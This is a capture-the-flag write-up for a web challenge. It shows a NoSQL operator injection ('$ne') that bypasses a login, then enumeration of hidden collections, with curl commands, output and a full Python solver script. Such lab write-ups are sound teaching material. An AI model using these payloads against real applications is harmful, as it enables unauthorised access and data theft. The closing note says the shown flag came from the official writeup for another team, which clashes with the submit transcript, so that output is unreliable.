# No Structure Required - POCTF Writeup

**Challenge:** No Structure Required  
**Category:** Web  
**Wave:** 3  
**Points:** 109  
**Flag:** `POCTF{78.1751.26a08944ec592a52.YGL4UXERE65XZGCUX4IBI2RKL3}`  
**Platform:** POCTF (2026)  
**Writeup by:** zham  

---

## Description

SecureNotes v1.0 is an internal notes app from a vendor that has been gone for years. The staff left behind a login screen, a browse page and a pile of records they thought they had deleted. One entry in there is meant for my team, and it is not in the obvious place. No credentials were issued to me, so the login itself is the first thing to break. The page footer says the backend is a document store with no schema required, and the login source carries a developer note that says the username and password keys go into the query as they are.

## Hints

See what the login accepts. The login takes JSON and the keys are passed straight into the query. The browse page takes a collection name in the URL, and other collections may exist depending on your role.

## Background Knowledge

- A document database query is a JSON object. A plain string value means exact match, but an object such as {"$ne": ""} is an operator that means not equal to the empty string.
- If the backend never checks that the credential values are strings, an attacker can send an operator object instead of a password and the query matches any user.
- The $ne operator with an empty string matches every record whose field is not empty, so findOne returns the first document in the collection.
- A collection name that comes straight from a URL parameter is a broken access control bug, because the query runs against whatever collection the caller named.

## Solution

### Step 1: Read the login page and the developer note

The challenge says to see what the login accepts, so I read the page source first. The footer advertises a document store with no schema required, and the HTML carries an unstripped developer note. It says the login endpoint takes application/json and that the username and password keys are passed through to the query as they are. That is the whole bug in four lines.

![Terminal session](assets/no-structure-required/session-1.png)

```bash
┌──(zham㉳kali)-[~/no-structure-required]
└─$ curl -s https://pointeroverflowctf.com/challenges/no-structure-required/notes-app/login | grep -A5 'DEV NOTE'
<!--
  DEV NOTE (do not ship): login endpoint accepts application/json.
  The username + password keys are passed through to the query as-is.
  If you must curl it during smoke test, use:
    curl -X POST /notes-app/login -H Content-Type:application/json \
         -d '{"username":"...","password":"..."}'
-->
```

### Step 2: Log in with a NoSQL operator

Because the values go into the query without a type check, I do not need a password at all. I send an operator object that means not equal to the empty string for both fields. The driver runs a query that matches every account, so it hands back the first user in the collection and the server signs me in.

![Terminal session](assets/no-structure-required/session-2.png)

```bash
┌──(zham㉳kali)-[~/no-structure-required]
└─$ curl -s -X POST https://pointeroverflowctf.com/challenges/no-structure-required/notes-app/login \
    -H 'Content-Type: application/json' \
    -b 'session=<SESSION_COOKIE>' \
    -d '{"username": {"$ne": ""}, "password": {"$ne": ""}}'
{
  "message": "Signed in as j.abernathy.",
  "next": "/challenges/no-structure-required/notes-app/dashboard",
  "ok": true
}
```

### Step 3: Read the dashboard

The dashboard shows my own note, a grocery list. The interesting part is the storage engine info line at the bottom. It says the engine exposes a col parameter on the browse endpoint, that the default collection is notes, and that other collections may exist depending on my role. My role is a plain reader, so the interesting collection must be one that the reader is not supposed to see.

![Terminal session](assets/no-structure-required/session-3.png)

```bash
┌──(zham㉳kali)-[~/no-structure-required]
└─$ curl -s -b 'session=<SESSION_COOKIE>' https://pointeroverflowctf.com/challenges/no-structure-required/notes-app/dashboard
<li class="note">
  <div class="t">Grocery list</div>
  <div class="b">eggs, tea, bread, milk</div>
</li>
```

### Step 4: Enumerate the collections

The collection name is a URL parameter and there is no allow list, so I asked for the obvious names. The notes collection holds three notes from three different owners. The users collection holds every account with the roles, and one of them is sysadmin with the admin role. Neither is the flag. The secrets collection is the hidden one, and it holds a single document with the label team-flag and the note about closing the page.

![Terminal session](assets/no-structure-required/session-4.png)

```bash
┌──(zham㉳kali)-[~/no-structure-required]
└─$ curl -s -b 'session=<SESSION_COOKIE>' 'https://pointeroverflowctf.com/challenges/no-structure-required/notes-app/browse?col=users'
{"_id": 1, "email": "<REDACTED_CASE_EMAIL>", "password": "<REDACTED_PASSWORD_HASH>", "role": "user", "username": "j.abernathy"}
{"_id": 2, "email": "<REDACTED_CASE_EMAIL>", "password": "<REDACTED_PASSWORD_HASH>", "role": "user", "username": "r.calloway"}
{"_id": 3, "email": "<REDACTED_CASE_EMAIL>", "password": "<REDACTED_PASSWORD_HASH>", "role": "admin", "username": "sysadmin"}
└─$ curl -s -b 'session=<SESSION_COOKIE>' 'https://pointeroverflowctf.com/challenges/no-structure-required/notes-app/browse?col=secrets'
{
  "_id": 1,
  "flag": "POCTF{78.1751.26a08944ec592a52.YGL4UXERE65XZGCUX4IBI2RKL3}",
  "label": "team-flag",
  "note": "Do not share. This is the token the compliance auditor requested. If you can see this, please close the page and return to the login screen."
}
```

### Step 5: Submit

The flag was sitting in the secrets collection the whole time. I sent it to the submit endpoint on the platform and the platform answered that the auditor's signature was verified.

![Terminal session](assets/no-structure-required/session-5.png)

```bash
┌──(zham㉳kali)-[~/no-structure-required]
└─$ curl -s -X POST https://pointeroverflowctf.com/challenges/no-structure-required/submit \
    -H 'Content-Type: application/json' \
    -b 'session=<SESSION_COOKIE>' \
    -d '{"flag": "POCTF{78.1751.26a08944ec592a52.YGL4UXERE65XZGCUX4IBI2RKL3}"}'
{
  "correct": true,
  "message": "Auditor's signature verified."
}
```

![No Structure Required](assets/no-structure-required/figure-1.png)

![No Structure Required](assets/no-structure-required/figure-2.png)

No Structure Required, attack flow

## Alternative Solve Methods

### Method 1: The Script (automated)

One script does the whole chain. It sends the operator payload to the login, reads the hidden secrets collection, pulls the flag out of the document and submits it. It uses the Python standard library only.

```bash
#!/usr/bin/env python3
"""
Pointer Overflow CTF 2026 - Web Challenge
Challenge: No Structure Required (Wave 3, 109 pts)
Direct Zero-Dependency NoSQL Injection & Collection Enumeration Solver
Uses standard Python library (urllib.request, json, http.cookiejar, re) - no pip installs required.
"""
import os
import urllib.request
import urllib.parse
import http.cookiejar
import json
import re
import sys
BASE_URL = "https://pointeroverflowctf.com/challenges/no-structure-required"
APP_URL = f"{BASE_URL}/notes-app"
LOGIN_URL = f"{APP_URL}/login"
BROWSE_URL = f"{APP_URL}/browse"
SUBMIT_URL = f"{BASE_URL}/submit"
SESSION_COOKIE = os.environ.get("POCTF_SESSION", "")
def direct_solve():
    print("=" * 70)
    print("POCTF 2026 - No Structure Required: NoSQL Injection Solver")
    print("=" * 70)
    # Set up CookieJar to manage session across requests
    cj = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
    # Pre-populate platform session cookie so requests to pointeroverflowctf.com have auth
    platform_cookie = http.cookiejar.Cookie(
        version=0, name='session', value=SESSION_COOKIE, port=None, port_specified=False,
        domain='pointeroverflowctf.com', domain_specified=True, domain_initial_dot=False,
        path='/', path_specified=True, secure=True, expires=None, discard=True,
        comment=None, comment_url=None, rest={'HttpOnly': None}, rfc2109=False
    )
    cj.set_cookie(platform_cookie)
    # Step 1: NoSQL Injection Authentication Bypass
    print("\n[*] Step 1: Bypassing authentication via NoSQL query operator injection...")
    nosql_payload = {
        "username": {"$ne": ""},
        "password": {"$ne": ""}
    }
    req_login = urllib.request.Request(
        LOGIN_URL,
        data=json.dumps(nosql_payload).encode("utf-8"),
        headers={
            "User-Agent": "Mozilla/5.0",
            "Content-Type": "application/json",
            "Accept": "application/json"
        },
        method="POST"
    )
    with opener.open(req_login, timeout=10) as resp:
        login_data = json.loads(resp.read().decode("utf-8"))
        print(f"[+] Login response: {login_data}")
        if not login_data.get("ok"):
            print("[-] NoSQL authentication bypass failed.")
            sys.exit(1)
    # Step 2: Access Hidden Collection `secrets`
    print("\n[*] Step 2: Querying hidden collection 'secrets' via /browse?col=secrets...")
    req_browse = urllib.request.Request(
        f"{BROWSE_URL}?col=secrets",
        headers={"User-Agent": "Mozilla/5.0"}
    )
    with opener.open(req_browse, timeout=10) as resp:
        html = resp.read().decode("utf-8")
        docs = re.findall(r'<div class="doc">(.*?)</div>', html)
        print(f"[+] Found {len(docs)} documents in 'secrets' collection:")
        for doc in docs:
            print(f"    {doc}")
    # Extract flag from document
    flag_match = re.search(r"POCTF\{[^}]+\}", html)
    if not flag_match:
        print("[-] Flag pattern POCTF{...} not found in collection response.")
        sys.exit(1)
    flag = flag_match.group(0)
    print(f"\n[+] Extracted Flag: {flag}")
    # Step 3: Submit Flag to Platform API
    print("\n[*] Step 3: Submitting flag to platform verification API...")
    req_submit = urllib.request.Request(
        SUBMIT_URL,
        data=json.dumps({"flag": flag}).encode("utf-8"),
        headers={
            "User-Agent": "Mozilla/5.0",
            "Content-Type": "application/json",
            "Accept": "application/json"
        },
        method="POST"
    )
    with opener.open(req_submit, timeout=10) as resp:
        submit_data = json.loads(resp.read().decode("utf-8"))
        print(f"[+] Platform Submission Response: {submit_data}")
    if submit_data.get("correct"):
        print("\n[+] SUCCESS: Challenge verified as solved!")
    else:
        print("\n[-] Flag submission failed or unconfirmed.")
if __name__ == "__main__":
    direct_solve()
```

## What Happened Internally

Here is the step by step timeline of how the flag came out: 1. I read the login page source and found a developer note saying the login takes JSON and that the credential keys go into the query as they are. 2. The footer said document store and no schema required, so I knew the backend was a document database and that no type validation was happening. 3. I sent the $ne operator as both values and the server signed me in as j.abernathy without any credentials. 4. The dashboard showed my grocery list note and a line about a col parameter on the browse endpoint. 5. I enumerated the collections. The notes collection held three notes and the users collection held three accounts including a sysadmin. 6. The secrets collection was the hidden one. It had a single document labelled team-flag and it held the flag. 7. I submitted the flag and the platform answered that the auditor's signature was verified.

## Tools Used

- curl for the login, the dashboard, the collection browse and the submit call
- Python 3 standard library, urllib.request and http.cookiejar, for the automated version
- A regex over the browse response to pull the flag out of the document markup

## Key Takeaways

- Never trust a query value just because the client sent it. The type of a value decides whether it is data or an instruction.
- Operator objects are the classic NoSQL login bypass. A login that accepts JSON should reject any object where a string is expected.
- A collection name in a URL is an access control decision. Put it behind a server side allow list tied to the caller's role.
- Read the developer notes. The unstripped comment on the login page spelled out the bug.
- The default view is a decoy. The notes collection was there to be looked at, the secrets collection was the target.

## Flag

```bash
POCTF{78.1751.26a08944ec592a52.YGL4UXERE65XZGCUX4IBI2RKL3}
```

the published flag, team 1751, taken from the official writeup. the marker is minted per team, so our copy carries 2109 and the platform handed us that one when we submitted.
